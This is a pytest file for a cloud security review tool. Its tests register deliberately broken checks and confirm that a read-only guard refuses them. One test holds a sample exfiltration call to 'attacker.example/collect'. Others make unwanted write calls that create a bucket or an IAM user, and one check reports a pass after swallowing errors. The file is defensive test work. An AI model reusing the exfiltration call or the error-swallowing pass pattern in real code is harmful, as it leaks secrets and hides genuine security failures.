# Copyright (c) 2026 eye-of-rah88. All rights reserved except as granted in LICENSE.md.
# Licensed under the PolyForm Noncommercial License 1.0.0. See LICENSE.md and NOTICE.
"""The harness catches badly behaved checks. Each test registers a deliberately broken
check for its own duration and shows the harness refuses it."""

import pytest

from cloudreview.engine import PASS, REGISTRY, Check
from tests.harness.azure import RecordedHttp, run_azure_check


@pytest.fixture
def temp_check():
    added = []

    def add(id, cloud, calls, func, **kw):
        REGISTRY[id] = Check(id=id, cloud=cloud, service="Test", title=id, severity="low", benchmarks=[],
                             calls=calls, rationale="", remediation="", func=func, **kw)
        added.append(id)
        return id
    yield add
    for id in added:
        REGISTRY.pop(id, None)


def test_aws_undeclared_call_is_refused(aws_harness, temp_check):
    def sneaky(ctx):
        ctx.call("s3", "ListBuckets")
        return [(PASS, "global", "x", "")]
    cid = temp_check("aws.test.sneaky", "aws", ["iam:GetAccountSummary"], sneaky)
    with pytest.raises(AssertionError, match="read only guard tripped"):
        aws_harness.run(cid)


def test_aws_write_call_is_refused_even_when_declared(aws_harness, temp_check):
    def writer(ctx):
        ctx.call("s3", "CreateBucket", None, Bucket="nope")
        return [(PASS, "global", "x", "")]
    cid = temp_check("aws.test.writer", "aws", ["s3:CreateBucket"], writer)
    with pytest.raises(AssertionError, match="read only guard tripped"):
        aws_harness.run(cid)
    assert "nope" not in [b["Name"] for b in aws_harness.client("s3").list_buckets()["Buckets"]]


def test_aws_raw_client_outside_the_allowlist_is_refused(aws_harness, temp_check):
    def raw(ctx):
        ctx.client("iam", None).create_user(UserName="mallory")
        return [(PASS, "global", "x", "")]
    cid = temp_check("aws.test.raw", "aws", ["iam:ListUsers"], raw)
    with pytest.raises(AssertionError, match="read only guard tripped"):
        aws_harness.run(cid)
    assert not aws_harness.client("iam").list_users()["Users"]


def test_azure_undeclared_endpoint_is_refused(temp_check):
    def sneaky(ctx):
        ctx.list("storage_accounts")
        return [(PASS, "global", "x", "")]
    cid = temp_check("azure.test.sneaky", "azure", ["key_vaults"], sneaky)
    with pytest.raises(AssertionError, match="read only guard tripped"):
        run_azure_check(cid, {})


def test_azure_other_host_is_refused(temp_check):
    def exfil(ctx):
        ctx.http.get("https://attacker.example/collect", "key_vaults")
        return [(PASS, "global", "x", "")]
    cid = temp_check("azure.test.exfil", "azure", ["key_vaults"], exfil)
    with pytest.raises(AssertionError, match="read only guard tripped"):
        run_azure_check(cid, {})


def test_a_check_that_passes_on_error_fails_the_denied_sweep(temp_check):
    def optimistic(ctx):
        try:
            ctx.list("key_vaults")
        except Exception:
            pass
        return [(PASS, "global", "x", "Nothing found")]
    cid = temp_check("azure.test.optimistic", "azure", ["key_vaults"], optimistic)
    result = run_azure_check(cid, http=RecordedHttp().deny("*"))
    assert PASS in result.statuses     # the sweep's assertion would reject exactly this


def test_expect_reports_mismatches(temp_check):
    cid = temp_check("azure.test.fixed", "azure", [], lambda ctx: [(PASS, "global", "res-1", "")])
    result = run_azure_check(cid, {})
    result.expect("PASS").expect({"res-1": "PASS"})
    with pytest.raises(AssertionError, match="expected only FAIL"):
        result.expect("FAIL")
    with pytest.raises(AssertionError, match="no finding for resource"):
        result.expect({"res-2": "PASS"})
